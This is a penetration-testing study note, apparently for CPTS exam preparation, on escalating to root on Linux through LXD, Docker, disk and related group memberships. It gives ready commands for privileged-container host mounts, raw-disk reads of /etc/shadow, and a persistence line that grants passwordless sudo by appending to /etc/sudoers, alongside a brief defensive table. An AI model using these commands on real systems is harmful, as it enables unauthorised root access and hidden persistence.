---
tags:
  - cpts
  - penetration-testing
  - privileged-groups
date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Privileged Groups

> **🎯 Objective:** Identify and exploit elevated Linux group memberships for privilege escalation.

---

## 📋 Overview

Certain Linux groups provide elevated privileges that can be exploited to gain root access through container access, disk manipulation, or administrative file access.

**Key Concepts:**
- LXD Group
- Docker Group
- Disk Group
- ADM Group
- Shadow Group
- Staff Group

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
id
groups
cat /etc/group
```

### Service-Specific Enumeration
```bash
getent group lxd
getent group docker
getent group disk
getent group adm
getent group shadow
getent group staff
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LXD Group Membership | Container root = host root | High |
| Docker Group Membership | Host filesystem access via containers | Medium-High |
| Disk Group Membership | Raw device access | High |
| ADM Group Membership | Log file access | Low-Medium |
| Shadow Group Membership | /etc/shadow access | Critical |

### Misconfiguration Checklist
- [ ] LXD group membership detected
- [ ] Docker group membership detected
- [ ] Disk group membership detected
- [x] ADM group membership detected

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: LXD Privilege Escalation
```bash
lxc init alpine pwn -c security.privileged=true && lxc config device add pwn host disk source=/ path=/mnt/root recursive=true && lxc start pwn && lxc exec pwn /bin/sh
```

### Attack Vector 2: Docker Privilege Escalation
```bash
docker run -v /:/hostfs -it ubuntu bash
chroot /hostfs
```

### Attack Vector 3: Disk Group Exploitation
```bash
debugfs /dev/sda1
cat /etc/shadow
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# LXD container access
lxc exec container_name /bin/sh

# Docker host filesystem access
docker run -v /:/mnt -it ubuntu

# Disk group raw device access
debugfs /dev/sda1
```

### Persistence & Lateral Movement
```bash
# Add user to sudoers file
echo "user ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers
```

---

## 🗺️ Exam Mental Model

```text
Privileged Groups -> [LXD, Docker, Disk, ADM, Shadow, Staff] -> [Container Access, Filesystem Manipulation, Raw Device Access]
```

> [!SUCCESS] Privileged Group Rule of Thumb
> Check for membership in LXD, Docker, Disk, ADM, and Shadow groups to identify potential privilege escalation vectors.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LXD group exploitation | Monitor container creation and access logs | Restrict LXD group membership |
| Docker group abuse | Audit Docker images and containers for unauthorized mounts | Limit Docker group membership |
| Disk group misuse | Monitor raw device access attempts | Control disk group permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Membership in LXD, Docker, Disk, ADM, Shadow, or Staff groups can provide immediate privilege escalation paths.
> 2. Use `getent` and `id` commands to enumerate group membership.
> 3. Exploit container access, filesystem manipulation, and raw device access for privilege escalation.

---

## 🔗 Related Topics

- [[Linux Privilege Escalation]]
- [[Container Security]]
- [[Filesystem Permissions]]

---

## 🧪 Practice

- [ ] HTB Room: Privileged Groups
- [ ] CTF Challenge: Exploit Docker Group Membership